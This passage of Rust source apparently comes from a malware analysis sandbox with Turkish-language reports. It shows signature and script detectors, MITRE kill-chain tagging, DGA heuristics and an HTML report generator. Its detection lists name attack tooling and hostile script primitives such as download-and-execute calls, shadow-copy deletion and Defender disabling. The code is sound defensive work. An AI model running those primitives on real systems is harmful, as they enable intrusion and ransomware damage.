        || code.starts_with("T1197")
        || code.starts_with("T1568")
    {
        "Command and Control"
    } else if code.starts_with("T1048") {
        "Exfiltration"
    } else if code.starts_with("T1490")
        || code.starts_with("T1565")
        || code.starts_with("T1489")
        || code.starts_with("T1486")
    {
        "Impact"
    } else {
        "Other"
    }
}

/// Pure-Rust high-confidence signature scanner (`KDX-STAT-009`) excluding PDB debug files to avoid false positives.
fn scan_static_signatures(sample_bytes: &[u8]) -> Option<BehavioralFinding> {
    if sample_bytes.len() < 32 || sample_bytes.starts_with(b"Microsoft C/C++ MSF") {
        return None;
    }
    let slice = &sample_bytes[..sample_bytes.len().min(4 * 1024 * 1024)];
    let mut hits = Vec::new();

    if bytes_contain_ascii_ci(slice, b"\\pipe\\msagent_")
        || bytes_contain_ascii_ci(slice, b"\\pipe\\msse-")
        || (bytes_contain_ascii_ci(slice, b"reflectiveloader")
            && bytes_contain_ascii_ci(slice, b"beacon.dll"))
    {
        hits.push("Signature: CobaltStrike.Beacon.PipeOrReflectiveLoader".to_string());
    }
    if (bytes_contain_ascii_ci(slice, b"gentilkiwi")
        && (bytes_contain_ascii_ci(slice, b"sekurlsa::")
            || bytes_contain_ascii_ci(slice, b"lsadump::")))
        || (bytes_contain_ascii_ci(slice, b"mimikatz")
            && bytes_contain_ascii_ci(slice, b"sekurlsa::"))
    {
        hits.push("Signature: HackTool.Win32.Mimikatz".to_string());
    }
    if bytes_contain_ascii_ci(slice, b"metsrv.dll") && bytes_contain_ascii_ci(slice, b"stdapi_") {
        hits.push("Signature: Backdoor.Metasploit.Meterpreter".to_string());
    }
    if bytes_contain_ascii_ci(slice, b"all your files have been encrypted")
        && (bytes_contain_ascii_ci(slice, b".onion") || bytes_contain_ascii_ci(slice, b"bitcoin"))
    {
        hits.push("Signature: Ransom.Generic.RansomNotePattern".to_string());
    }

    if hits.is_empty() {
        None
    } else {
        Some(BehavioralFinding {
            rule_id: "KDX-STAT-009".to_string(),
            title: "Yüksek Güvenilirlikli Tehdit İmzası (Statik İmza Motoru)".to_string(),
            mitre_technique: "T1027 (Obfuscated Files or Information)".to_string(),
            severity: Severity::Critical,
            evidence: hits,
        })
    }
}

fn analyze_non_pe_script(
    sample_bytes: &[u8],
    findings: &mut Vec<BehavioralFinding>,
    decoded_commands: &mut Vec<DecodedPayload>,
) {
    if !(16..=2_097_152).contains(&sample_bytes.len())
        || sample_bytes.starts_with(b"Microsoft C/C++ MSF")
    {
        return;
    }
    let printable = sample_bytes
        .iter()
        .filter(|&&b| (0x20..=0x7e).contains(&b) || matches!(b, b'\r' | b'\n' | b'\t'))
        .count();
    if printable * 100 < sample_bytes.len() * 85 {
        return;
    }
    let Ok(text) = std::str::from_utf8(sample_bytes) else {
        return;
    };
    let lower = text.to_ascii_lowercase();
    const SCRIPT_PRIMITIVES: &[&str] = &[
        "invoke-expression",
        "frombase64string",
        "downloadstring",
        "downloadfile",
        "net.webclient",
        "wscript.shell",
        "-encodedcommand",
        "set-mppreference",
        "disablerealtimemonitoring",
        "vssadmin delete shadows",
        "activexobject",
        "msxml2.xmlhttp",
        "shell.application",
    ];
    let mut hits: Vec<String> = SCRIPT_PRIMITIVES
        .iter()
        .filter(|kw| lower.contains(**kw))
        .map(|kw| (*kw).to_string())
        .collect();
    if lower
        .split_whitespace()
        .any(|tok| matches!(tok, "iex" | "-enc" | "-ec"))
    {
        hits.push("iex/-enc".to_string());
    }
    if hits.len() < 2 {
        return;
    }

    findings.push(BehavioralFinding {
        rule_id: "KDX-STAT-008".to_string(),
        title: "Şüpheli Betik / Script İndirici (PS/VBS/HTA/Batch)".to_string(),
        mitre_technique: "T1059 (Command and Scripting Interpreter)".to_string(),
        severity: Severity::High,
        evidence: hits,
    });

    let ind = extract_static_indicators(sample_bytes);
    let external_urls: Vec<String> = ind
        .urls
        .into_iter()
        .filter(|u| !is_benign_toolchain_url(u))
        .collect();
    if !external_urls.is_empty() && !findings.iter().any(|f| f.rule_id == "KDX-STAT-004") {
        findings.push(BehavioralFinding {
            rule_id: "KDX-STAT-004".to_string(),
            title: "Betik İçinde Gömülü Harici C2 / İndirme URL'leri".to_string(),
            mitre_technique: "T1071 (Application Layer Protocol)".to_string(),
            severity: Severity::Low,
            evidence: external_urls,
        });
    }

    let tokens: Vec<&str> = text.split_whitespace().collect();
    for pair in tokens.windows(2) {
        let flag = pair[0].to_ascii_lowercase();
        if matches!(
            flag.as_str(),
            "-encodedcommand" | "/encodedcommand" | "-enc" | "-ec"
        ) {
            let payload = pair[1].trim_matches(|c: char| matches!(c, '"' | '\'' | ';' | ')'));
            if payload.len() >= 8
                && let Some(raw) = decode_base64(payload)
                && let Some(decoded_text) = decode_utf16le_or_utf8_text(&raw)
                && !decoded_commands
                    .iter()
                    .any(|d| d.decoded_text == decoded_text)
            {
                decoded_commands.push(DecodedPayload {
                    source: "script-static-encoded-command".to_string(),
                    encoded_preview: payload.chars().take(48).collect(),
                    decoded_text,
                });
            }
        }
    }
}

fn build_kill_chain(findings: &[BehavioralFinding]) -> Vec<KillChainStage> {
    const TACTIC_ORDER: &[&str] = &[
        "Execution",
        "Persistence",
        "Defense Evasion",
        "Credential Access",
        "Discovery",
        "Lateral Movement",
        "Command and Control",
        "Exfiltration",
        "Impact",
        "Other",
    ];
    let mut grouped: std::collections::HashMap<&'static str, (usize, Severity, BTreeSet<String>)> =
        std::collections::HashMap::new();
    for f in findings {
        let tactic = classify_mitre_tactic(&f.mitre_technique);
        let entry = grouped
            .entry(tactic)
            .or_insert_with(|| (0, f.severity, BTreeSet::new()));
        entry.0 += 1;
        if f.severity > entry.1 {
            entry.1 = f.severity;
        }
        if let Some(code) = f.mitre_technique.split_whitespace().next()
            && !code.is_empty()
        {
            entry.2.insert(code.to_string());
        }
    }
    TACTIC_ORDER
        .iter()
        .filter_map(|&tactic| {
            grouped
                .remove(tactic)
                .map(|(count, max_sev, techs)| KillChainStage {
                    tactic: tactic.to_string(),
                    finding_count: count,
                    max_severity: max_sev,
                    techniques: techs.into_iter().collect(),
                })
        })
        .collect()
}

fn derive_behavioral_tags(
    findings: &[BehavioralFinding],
    decoded_commands: &[DecodedPayload],
    quarantined: &[QuarantinedArtifact],
) -> Vec<String> {
    let mut tags = BTreeSet::new();
    if !decoded_commands.is_empty() {
        tags.insert("obfuscation".to_string());
    }
    if !quarantined.is_empty() {
        tags.insert("dropper".to_string());
    }
    for f in findings {
        let code = f
            .mitre_technique
            .split_whitespace()
            .next()
            .unwrap_or(&f.mitre_technique);
        match f.rule_id.as_str() {
            "KDX-DYN-004" | "KDX-DYN-005" | "KDX-DYN-023" => {
                tags.insert("ransomware".to_string());
            }
            "KDX-DYN-003" | "KDX-DYN-006" | "KDX-DYN-024" => {
                tags.insert("dropper".to_string());
            }
            "KDX-NET-001" | "KDX-STAT-004" => {
                tags.insert("c2-network".to_string());
            }
            "KDX-NET-002" => {
                tags.insert("dga".to_string());
                tags.insert("c2-network".to_string());
            }
            "KDX-NET-003" => {
                tags.insert("beaconing".to_string());
                tags.insert("c2-network".to_string());
            }
            "KDX-NET-004" => {
                tags.insert("exfiltration".to_string());
                tags.insert("c2-network".to_string());
            }
            "KDX-STAT-001" | "KDX-STAT-002" | "KDX-STAT-005" | "KDX-STAT-007" => {
                tags.insert("packed".to_string());
            }
            "KDX-STAT-008" => {
                tags.insert("script-or-dotnet".to_string());
                tags.insert("obfuscation".to_string());
            }
            "KDX-STAT-009" => {
                tags.insert("threat-signature".to_string());
            }
            "KDX-STAT-010" => {
                tags.insert("ransomware".to_string());
                tags.insert("crypto".to_string());
            }
            "KDX-DYN-030" => {
                tags.insert("ransomware".to_string());
            }
            "KDX-DYN-031" | "KDX-DYN-032" | "KDX-DYN-035" | "KDX-DYN-036" => {
                tags.insert("persistence".to_string());
            }
            "KDX-NET-005" => {
                tags.insert("c2-network".to_string());
            }
            "KDX-DYN-033" => {
                tags.insert("evasion".to_string());
            }
            "KDX-DYN-034" => {
                tags.insert("injection-api".to_string());
            }
            "KDX-STAT-006" => {
                tags.insert("evasion".to_string());
            }
            "KDX-STAT-003" => {
                tags.insert("injection-api".to_string());
            }
            _ => {}
        }
        if code.starts_with("T1490") {
            tags.insert("ransomware".to_string());
        } else if code.starts_with("T1105") {
            tags.insert("dropper".to_string());
        } else if code.starts_with("T1071") {
            tags.insert("c2-network".to_string());
        } else if code.starts_with("T1048") {
            tags.insert("exfiltration".to_string());
        } else if code.starts_with("T1568") {
            tags.insert("dga".to_string());
        } else if code.starts_with("T1547")
            || code.starts_with("T1546")
            || code.starts_with("T1543")
            || code.starts_with("T1053")
        {
            tags.insert("persistence".to_string());
        } else if code.starts_with("T1059") || code.starts_with("T1027") {
            tags.insert("obfuscation".to_string());
        } else if code.starts_with("T1562")
            || code.starts_with("T1070")
            || code.starts_with("T1564")
            || code.starts_with("T1497")
        {
            tags.insert("evasion".to_string());
        } else if code.starts_with("T1003") {
            tags.insert("credential-access".to_string());
        } else if code.starts_with("T1033") {
            tags.insert("discovery".to_string());
        } else if code.starts_with("T1021") {
            tags.insert("lateral-movement".to_string());
        } else if code.starts_with("T1218")
            || code.starts_with("T1047")
            || code.starts_with("T1197")
        {
            tags.insert("lolbin".to_string());
        } else if code.starts_with("T1106") {
            tags.insert("injection-api".to_string());
        }
    }
    tags.into_iter().collect()
}

fn is_likely_dga_domain(domain: &str) -> bool {
    let left = domain.trim().split('.').next().unwrap_or("");
    if left.len() < 14 || left.chars().any(char::is_whitespace) {
        return false;
    }
    let lower = left.to_ascii_lowercase();
    if shannon_entropy(lower.as_bytes()) < 3.6 {
        return false;
    }
    let has_digit = lower.bytes().any(|b| b.is_ascii_digit());
    let distinct_consonants = lower
        .bytes()
        .filter(|b| {
            b.is_ascii_alphabetic() && !matches!(b, b'a' | b'e' | b'i' | b'o' | b'u' | b'y')
        })
        .collect::<BTreeSet<_>>()
        .len();
    has_digit || distinct_consonants >= 5
}

/// Render a self-contained AsphDex-themed single-file HTML report (all dynamic text HTML-escaped).
pub fn render_html_report(report: &AnalysisReport, events: &[TelemetryEvent]) -> String {
    let mut findings_html = String::new();
    if report.findings.is_empty() {
        findings_html.push_str("<p class='muted'>Davranışsal kural tetiklenmedi.</p>");
    } else {
        for f in &report.findings {
            let ev_list: String = f
                .evidence
                .iter()
                .map(|e| format!("<li><code>{}</code></li>", escape_html(e)))
                .collect();
            let sev_cls = match f.severity {
                Severity::Critical | Severity::High => "sev-high",
                Severity::Medium => "sev-med",
                _ => "sev-low",
            };
            findings_html.push_str(&format!(
                "<div class='card'><div class='row'><span class='badge {sev_cls}'>{} · {}</span><strong>{}</strong><span class='tag'>{}</span></div><ul>{}</ul></div>",
                escape_html(f.severity.label()),
                escape_html(&f.rule_id),
                escape_html(&f.title),
                escape_html(&f.mitre_technique),
                ev_list
            ));
        }
    }

    let mut proc_items = String::new();
    for ev in events.iter().filter(|e| e.kind == EventKind::ProcessStart) {
        let indent = if ev.parent_process_guid.is_some() {
            "└─ "
        } else {
            "● "
        };
        let guid = ev.process_guid.as_deref().unwrap_or("-");
        proc_items.push_str(&format!(
            "<li><code>{indent}{}</code> <span class='muted'>[{}]</span></li>",
            escape_html(&ev.detail),
            escape_html(guid)
        ));
    }
    if proc_items.is_empty() {
        proc_items.push_str("<li class='muted'>Process olayı kaydedilmedi.</li>");
    }

    let mut ioc_sections = String::new();
    for (title, items) in [
        ("Domain / DNS", &report.iocs.domains),
        ("Ağ Bağlantıları", &report.iocs.network_endpoints),
        ("HTTP İstekleri", &report.iocs.http_requests),
        ("TLS JA3 Parmak İzleri", &report.iocs.ja3_hashes),
        ("Mutex / Named Pipes", &report.iocs.mutexes_and_pipes),
        ("Bırakılan Dosyalar", &report.iocs.dropped_files),
        ("Registry Anahtarları", &report.iocs.registry_keys),
    ] {
        let joined = items.join("\n");
        let list_html = if items.is_empty() {
            "<li class='muted'>(yok)</li>".to_string()
        } else {
            items
                .iter()
                .map(|x| format!("<li><code>{}</code></li>", escape_html(x)))
                .collect()
        };
        ioc_sections.push_str(&format!(
            "<div class='card'><div class='row'><strong>{} ({})</strong><button class='btn' onclick='copyText(this)' data-copy='{}'>Kopyala</button></div><ul>{}</ul></div>",
            escape_html(title),
            items.len(),
            escape_html(&joined),
            list_html
        ));
    }

    let mut rows_html = String::new();
    for ev in events {
        let kind_str = ev.kind.as_str();
        rows_html.push_str(&format!(
            "<tr data-kind='{}'><td><code>{}</code></td><td><span class='tag'>{}</span></td><td><code>{}</code></td></tr>\n",
            escape_html(kind_str),
            escape_html(&ev.timestamp),
            escape_html(kind_str),
            escape_html(&ev.detail)
        ));
    }

    let pe_summary = match &report.static_pe {
        Some(pe) if pe.is_pe => {
            let total_fns: usize = pe.imports.iter().map(|d| d.functions.len()).sum();
            let mut base = format!(
                "PE {} | {} | Entropy: {:.2} | Sections: {} | IAT: {} DLL ({} fn)",
                escape_html(&pe.arch),
                escape_html(&pe.subsystem),
                pe.file_entropy,
                pe.sections.len(),
                pe.imports.len(),
                total_fns
            );
            if let Some(ts) = pe.compile_timestamp {
                base.push_str(&format!(
                    "<br><strong>Derleme Zamanı:</strong> <code>{}</code>",
                    escape_html(&format_pe_timestamp(ts))
                ));
            }
            if let Some(pdb) = &pe.pdb_path {
                base.push_str(&format!(
                    "<br><strong>PDB Yolu:</strong> <code>{}</code>",
                    escape_html(pdb)
                ));
            }
            if let Some(imph) = &pe.import_hash {
                base.push_str(&format!(
                    "<br><strong>Import Hash:</strong> <code>{}</code>",
                    escape_html(imph)
                ));
            }
            if let Some(rh) = &pe.rich_hash {
                base.push_str(&format!(
                    "<br><strong>Rich Hash:</strong> <code>{}</code> ({} girdi)",
                    escape_html(rh),
                    pe.rich_entries.len()
                ));
            }
            base.push_str(&format!(
                "<br><strong>Authenticode:</strong> {} · <strong>Exports:</strong> {}",
                if pe.has_authenticode {
                    "İmzalı"
                } else {
                    "İmzasız"
                },
                pe.exports.len()
            ));
            if pe.overlay_bytes > 0 {
                base.push_str(&format!(
                    " · <strong>Overlay:</strong> {} B (entropy={:.2})",
                    pe.overlay_bytes, pe.overlay_entropy
                ));
            }
            if pe.has_tls_callbacks {
                base.push_str(" · <strong>TLS Dir:</strong> Present");
            }
            if pe.is_dotnet {
                base.push_str(" · <strong>Runtime:</strong> .NET CLR");
            }
            if !pe.packer_sections.is_empty()
                || pe.timestomp_hint.is_some()
                || (pe.has_tls_callbacks && pe.high_entropy_packed_hint)
            {
                let mut anom = Vec::new();
                if pe.has_tls_callbacks && pe.high_entropy_packed_hint {
                    anom.push("TLS Callbacks (packed PE)".to_string());
                }
                if !pe.packer_sections.is_empty() {
                    anom.push(format!("Packer: {}", pe.packer_sections.join(", ")));
                }
                if let Some(ts_hint) = &pe.timestomp_hint {
                    anom.push(ts_hint.clone());
                }
                base.push_str(&format!(
                    "<br><strong>PE Anomalileri:</strong> <code>{}</code>",
                    escape_html(&anom.join(" | "))
                ));
            }
            if let Some(vi) = &pe.version_info
                && !vi.is_empty()
            {
                let mut parts = Vec::new();
                if let Some(v) = &vi.original_filename {
                    parts.push(format!("Original={v}"));
                }
                if let Some(v) = &vi.company_name {
                    parts.push(format!("Company={v}"));
                }
                if let Some(v) = &vi.product_name {
                    parts.push(format!("Product={v}"));
                }
                if let Some(v) = &vi.file_version {
                    parts.push(format!("Version={v}"));
                }
                if let Some(v) = &vi.file_description {
                    parts.push(format!("Desc={v}"));
                }
                base.push_str(&format!(
                    "<br><strong>PE Sürüm Bilgisi:</strong> <code>{}</code>",
                    escape_html(&parts.join(" · "))
                ));
            }
            base
        }
        Some(pe) => format!("Non-PE | Entropy: {:.2}", pe.file_entropy),
        None => "N/A".to_string(),
    };

    let mut iat_section = String::new();
    if !report.decoded_commands.is_empty() {
        let mut items = String::new();
        for dc in &report.decoded_commands {
            items.push_str(&format!(
                "<li><strong>{}</strong>: <code>{}</code> &rarr; <code>{}</code></li>",
                escape_html(&dc.source),
                escape_html(&dc.encoded_preview),
                escape_html(&dc.decoded_text)
            ));
        }
        iat_section.push_str(&format!(
            "<h2>Çözülen Komutlar (Base64 / PowerShell) ({})</h2><div class='card'><ul>{items}</ul></div>",
            report.decoded_commands.len()
        ));
    }
    if !report.quarantined_artifacts.is_empty() {
        let mut rows = String::new();
        for qa in &report.quarantined_artifacts {
            rows.push_str(&format!(
                "<tr><td><strong>{}</strong></td><td>{} B</td><td><code>{}</code></td><td><code>{}</code></td><td><code>{}</code></td></tr>",
                escape_html(&qa.file_name),
                qa.size_bytes,
                escape_html(&qa.guest_path),
                escape_html(&qa.sha256),
                escape_html(&qa.quarantine_rel_path),
            ));
        }
        iat_section.push_str(&format!(
            "<h2>Karantinaya Alınan Bırakılan Dosyalar ({})</h2><div class='card'><table><thead><tr><th>Dosya</th><th>Boyut</th><th>Guest Yolu</th><th>SHA-256</th><th>Karantina</th></tr></thead><tbody>{rows}</tbody></table></div>",
            report.quarantined_artifacts.len()
        ));
    }
    if let Some(pe) = &report.static_pe {
        if !pe.imports.is_empty() {
            let mut items = String::new();
            for imp in &pe.imports {
                let preview = if imp.functions.len() > 16 {
                    format!(
                        "{}, ... (+{})",
                        imp.functions[..16].join(", "),
                        imp.functions.len() - 16
                    )
                } else {
                    imp.functions.join(", ")
                };
                items.push_str(&format!(
                    "<li><strong>{}</strong> ({}) — <code>{}</code></li>",
                    escape_html(&imp.dll),
                    imp.functions.len(),
                    escape_html(&preview)
                ));
            }
            iat_section.push_str(&format!(
                "<h2>PE İçe Aktarma Tablosu (IAT)</h2><div class='card'><ul>{items}</ul></div>"
            ));
        }
        if !pe.exports.is_empty() {
            let preview: Vec<String> = pe
                .exports
                .iter()
                .take(40)
                .map(|e| format!("<code>{}</code>", escape_html(e)))
                .collect();
            let dll_hdr = pe
                .export_dll_name
                .as_deref()
                .map(escape_html)
                .unwrap_or_else(|| "module".to_string());
            let extra = if pe.exports.len() > 40 {
                format!(" <span class='muted'>(+{})</span>", pe.exports.len() - 40)
            } else {
                String::new()
            };
            iat_section.push_str(&format!(
                "<h2>PE Dışa Aktarma Tablosu (EAT)</h2><div class='card'><strong>{}</strong> ({}): {}{}</div>",
                dll_hdr,
                pe.exports.len(),
                preview.join(", "),
                extra
            ));
        }
    }

    let suite_section = match &report.suite_correlation {
        Some(corr) => {
            let asph_str = corr
                .asphdex_score
                .map_or_else(|| "N/A".to_string(), |s| format!("{s}/100"));
            let asph_verdict = corr.asphdex_verdict.as_deref().unwrap_or("N/A");
            let yara_str = if corr.asphdex_yara_hits.is_empty() {
                "0".to_string()
            } else {
                corr.asphdex_yara_hits.join(", ")
            };
            format!(
                "<div class='card'><div class='row'><span class='badge sev-med'>DEX SUITE KORELASYONU</span><strong>Birleşik Skor: {}/100 ({})</strong><span class='tag'>SHA-256 Eşleşme: {}</span></div><ul><li>AsphDex Statik: <code>{}</code> ({}) · YARA: <code>{}</code></li><li>Banshee Ağ IOC: <code>{}</code> gözlem · KineDex Dinamik: <code>{}/100</code></li></ul></div>",
                corr.combined_score,
                escape_html(&corr.combined_verdict),
                if corr.sha256_verified {
                    "Evet"
                } else {
                    "Hayır"
                },
                escape_html(&asph_str),
                escape_html(asph_verdict),
                escape_html(&yara_str),
                corr.banshee_ioc_count,
                report.risk_score,
            )
        }
        None => String::new(),
    };

    let screenshots_section = if report.screenshots.is_empty() {
        String::new()
    } else {
        let thumbs: String = report
            .screenshots
            .iter()
            .map(|rel| {
                let esc = escape_html(rel);
                format!(
                    "<a href='{esc}' target='_blank'><img src='{esc}' alt='VM Screenshot' style='max-width:340px;border:1px solid var(--line);border-radius:3px'></a>"
                )
            })
            .collect::<Vec<_>>()
            .join(" ");
        format!(
            "<h2>VM Ekran Görüntüleri ({})</h2><div class='card'><div class='row'>{thumbs}</div></div>",
            report.screenshots.len()
        )
    };

    // SVG semicircle arc length = PI * 80 = 251.3
    let dash = ((report.risk_score.min(100) as f64) / 100.0) * 251.3;
    let defanged_json = embed_script_json(&render_defanged_iocs(report));
    let yara_json = embed_script_json(&render_yara_rule(report));
    let sigma_json = embed_script_json(&render_sigma_rule(report));
    let nav_json = embed_script_json(&render_attack_navigator_layer(report));
    let misp_json = embed_script_json(&render_misp_event(report));
    let iocs_json = embed_script_json(&render_iocs_json(report));
    let tags_html = if report.tags.is_empty() {
        String::new()
    } else {
        let pills: String = report
            .tags
            .iter()
            .map(|tg| format!("<span class='tag'>{}</span>", escape_html(tg)))
            .collect::<Vec<_>>()
            .join(" ");
        format!("<div class='row' style='margin-top:8px'><strong>Etiketler:</strong> {pills}</div>")
    };
    let kill_chain_html = if report.kill_chain.is_empty() {
        String::new()
    } else {
        let stages: String = report
            .kill_chain
            .iter()
            .map(|st| {
                let cls = match st.max_severity {
                    Severity::Critical | Severity::High => "sev-high",
                    Severity::Medium => "sev-med",
                    _ => "sev-low",
                };
                format!(
                    "<span class='badge {cls}'>{} ({})</span>",
                    escape_html(&st.tactic),
                    st.finding_count
                )
            })
            .collect::<Vec<_>>()
            .join(" &rarr; ");
        format!(
            "<div class='row' style='margin-top:8px'><strong>Kill-Chain:</strong> {stages}</div>"
        )
    };
    let score_breakdown_section = if report.score_breakdown.is_empty() {
        String::new()
    } else {
        let rows: String = report
            .score_breakdown
            .iter()
            .map(|c| {
                let cls = match c.severity {
                    Severity::Critical | Severity::High => "sev-high",
                    Severity::Medium => "sev-med",
                    _ => "sev-low",
                };
                format!(
                    "<tr><td><code>{}</code></td><td>{}</td><td><span class='badge {cls}'>{}</span></td><td><strong>+{}</strong></td><td>{}</td></tr>",
                    escape_html(&c.rule_id),
                    escape_html(&c.category),
                    escape_html(c.severity.label()),
                    c.weight,
                    escape_html(&c.mitre_technique),
                )
            })
            .collect();
        format!(
            "<h2>Risk Skoru Dağılımı ({})</h2><div class='card'><table><thead><tr><th>Kural</th><th>Kategori</th><th>Şiddet</th><th>Ağırlık</th><th>MITRE ATT&amp;CK</th></tr></thead><tbody>{rows}</tbody></table></div>",
            report.score_breakdown.len()
        )
    };

    format!(
        r##"<!doctype html>
<html lang="tr">
<head>
<meta charset="utf-8">
<title>KineDex Raporu — {case_id}</title>
<style>
  :root {{ --bg:#050806; --surface:#09100c; --line:#1b3324; --green:#28ff73; --text:#e5f4e9; --muted:#82998a; --red:#ff4867; --warn:#d9ff55; --info:#69b7ff; }}
  body {{ font-family: system-ui, 'Segoe UI', sans-serif; background:var(--bg); color:var(--text); margin:24px auto; max-width:1160px; padding:0 16px; }}
  h1, h2 {{ color:var(--green); font-weight:700; letter-spacing:0.02em; }}
  .grid {{ display:grid; grid-template-columns:260px 1fr; gap:14px; margin-bottom:16px; }}
  .card {{ background:var(--surface); border:1px solid var(--line); border-radius:3px; padding:14px 16px; margin-bottom:12px; }}
  .row {{ display:flex; align-items:center; gap:10px; flex-wrap:wrap; }}
  .badge {{ font-family:monospace; font-size:11px; padding:2px 8px; border-radius:2px; border:1px solid currentColor; }}
  .sev-high {{ color:var(--red); }} .sev-med {{ color:var(--warn); }} .sev-low {{ color:var(--info); }}
  .tag {{ background:#0d1611; border:1px solid var(--line); color:var(--info); padding:2px 8px; border-radius:2px; font-family:monospace; font-size:11px; }}
  .muted {{ color:var(--muted); }}
  .btn {{ margin-left:auto; background:#0d1611; color:var(--green); border:1px solid #2e6b40; padding:4px 10px; border-radius:2px; cursor:pointer; font-family:monospace; font-size:11px; }}
  .filter-row .btn {{ margin-left:0; }}
  .btn.active, .btn:hover {{ background:#1b3324; }}
  table {{ width:100%; border-collapse:collapse; margin-top:8px; }}
  th, td {{ border-bottom:1px solid var(--line); padding:8px; text-align:left; font-size:12.5px; }}
  code {{ font-family:Consolas, monospace; color:#9effbb; word-break:break-all; }}
  ul {{ margin:8px 0 0 18px; padding:0; }}
  @media print {{
    body {{ background:#ffffff; color:#111111; max-width:none; margin:0; }}
    .card {{ background:#ffffff; border-color:#cccccc; break-inside:avoid; }}
    h1, h2 {{ color:#0a6b32; }}
    code {{ color:#111111; }}
    .btn {{ display:none; }}
  }}
</style>
</head>
<body>
  <h1>Kine<span style="color:#e5f4e9">Dex</span> Dinamik Analiz Raporu</h1>
  <div class="grid">
    <div class="card" style="text-align:center">
      <svg viewBox="0 0 200 120" width="210">
        <defs><linearGradient id="g" x1="0%" x2="100%"><stop offset="0%" stop-color="#24ff72"/><stop offset="55%" stop-color="#d7ff42"/><stop offset="100%" stop-color="#ff3d5e"/></linearGradient></defs>
        <path d="M20 100 A80 80 0 0 1 180 100" fill="none" stroke="#17231c" stroke-width="12" stroke-linecap="round"/>
        <path d="M20 100 A80 80 0 0 1 180 100" fill="none" stroke="url(#g)" stroke-width="12" stroke-linecap="round" stroke-dasharray="{dash:.1} 251.3"/>
        <text x="100" y="84" text-anchor="middle" fill="#e5f4e9" font-family="monospace" font-size="28" font-weight="bold">{score}</text>
        <text x="100" y="106" text-anchor="middle" fill="#82998a" font-size="11">/ 100</text>
      </svg>
      <div><strong>{verdict}</strong></div>
    </div>
    <div class="card">
      <div><strong>Case ID:</strong> <code>{case_id}</code></div>
      <div><strong>SHA-256:</strong> <code>{sha256}</code> ({size} bayt)</div>
      <div><strong>Statik PE:</strong> {pe_summary}</div>
      <div><strong>Toplam Olay:</strong> {total_events} · <strong>Bulgu:</strong> {finding_count}</div>
      {tags_html}
      {kill_chain_html}
      <div class="row" style="margin-top:10px">
        <button class="btn" style="margin-left:0" onclick="downloadArtifact('kdx-defanged','iocs-defanged.txt')">Defanged IOC İndir</button>
        <button class="btn" style="margin-left:0" onclick="downloadArtifact('kdx-yara','rule.yar')">YARA İndir</button>
        <button class="btn" style="margin-left:0" onclick="downloadArtifact('kdx-sigma','sigma-rule.yml')">Sigma İndir</button>
        <button class="btn" style="margin-left:0" onclick="downloadArtifact('kdx-nav','attack-layer.json')">ATT&amp;CK Navigator</button>
        <button class="btn" style="margin-left:0" onclick="downloadArtifact('kdx-misp','misp-event.json')">MISP JSON</button>
        <button class="btn" style="margin-left:0" onclick="downloadArtifact('kdx-iocs-json','iocs.json')">IOC JSON</button>
      </div>
    </div>
  </div>
  {suite_section}
  {score_breakdown_section}
  <h2>Bulgular ve MITRE ATT&amp;CK ({finding_count})</h2>
  {findings_html}
  {screenshots_section}
  {iat_section}
  <h2>Process Ağacı</h2>
  <div class="card"><ul>{proc_items}</ul></div>
  <h2>IOC Özeti</h2>
  {ioc_sections}
  <h2>Telemetri Zaman Çizelgesi ({total_events})</h2>
  <div class="row filter-row" style="margin-bottom:8px">
    <button class="btn active" onclick="filterKind('all', this)">Tümü</button>
    <button class="btn" onclick="filterKind('process-start', this)">process-start</button>
    <button class="btn" onclick="filterKind('file-write', this)">file-write</button>
    <button class="btn" onclick="filterKind('registry-write', this)">registry-write</button>
    <button class="btn" onclick="filterKind('network-connection', this)">network-connection</button>
    <button class="btn" onclick="filterKind('dns-query', this)">dns-query</button>
  </div>
  <table>
    <thead><tr><th>Zaman</th><th>Tür</th><th>Detay</th></tr></thead>
    <tbody>
      {rows_html}
    </tbody>
  </table>
<script type="application/json" id="kdx-defanged">{defanged_json}</script>
<script type="application/json" id="kdx-yara">{yara_json}</script>
<script type="application/json" id="kdx-sigma">{sigma_json}</script>
<script type="application/json" id="kdx-nav">{nav_json}</script>
<script type="application/json" id="kdx-misp">{misp_json}</script>
<script type="application/json" id="kdx-iocs-json">{iocs_json}</script>
<script>
function filterKind(kind, btn) {{
  document.querySelectorAll('tbody tr').forEach(r => {{
    r.style.display = (kind === 'all' || r.dataset.kind === kind) ? '' : 'none';
  }});
  btn.parentElement.querySelectorAll('.btn').forEach(b => b.classList.remove('active'));
  btn.classList.add('active');
}}
function copyText(btn) {{
  if (navigator.clipboard) navigator.clipboard.writeText(btn.dataset.copy || '');
  btn.textContent = 'Kopyalandı';
  setTimeout(() => btn.textContent = 'Kopyala', 1500);
}}
function downloadArtifact(elId, filename) {{
  const el = document.getElementById(elId);
  if (!el) return;
  const text = JSON.parse(el.textContent);
  const blob = new Blob([text], {{ type: 'text/plain;charset=utf-8' }});
  const url = URL.createObjectURL(blob);
  const a = document.createElement('a');
  a.href = url;
  a.download = filename;
  document.body.appendChild(a);
  a.click();
  a.remove();
  setTimeout(() => URL.revokeObjectURL(url), 1000);
}}
</script>
</body>
</html>
"##,
        case_id = escape_html(&report.case_id),
        sha256 = escape_html(&report.sample_sha256),
        size = report.sample_size_bytes,
        pe_summary = pe_summary,
        dash = dash,
        score = report.risk_score,
        verdict = escape_html(&report.verdict),
        finding_count = report.findings.len(),
        suite_section = suite_section,
        findings_html = findings_html,
        screenshots_section = screenshots_section,
        iat_section = iat_section,
        proc_items = proc_items,
        ioc_sections = ioc_sections,
        total_events = events.len(),
        rows_html = rows_html,
        tags_html = tags_html,
        kill_chain_html = kill_chain_html,
        defanged_json = defanged_json,
        yara_json = yara_json,
        sigma_json = sigma_json,
        nav_json = nav_json,
        misp_json = misp_json,
        iocs_json = iocs_json,
    )
}

fn embed_script_json(raw: &str) -> String {
    serde_json::to_string(raw)
        .unwrap_or_else(|_| "\"\"".to_string())
        .replace("</", "<\\/")
}

fn escape_html(input: &str) -> String {
    let mut out = String::with_capacity(input.len());
    for ch in input.chars() {
        match ch {
            '&' => out.push_str("&amp;"),
            '<' => out.push_str("&lt;"),
            '>' => out.push_str("&gt;"),
            '"' => out.push_str("&quot;"),
            '\'' => out.push_str("&#39;"),
            _ => out.push(ch),
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use kinedex_protocol::TelemetrySource;

    #[test]
    fn parses_minimal_pe64_header_safely() {
        let mut pe = vec![0u8; 512];
        pe[0] = b'M';
        pe[1] = b'Z';
        pe[0x3c..0x40].copy_from_slice(&0x80u32.to_le_bytes());
        pe[0x80..0x84].copy_from_slice(b"PE\0\0");
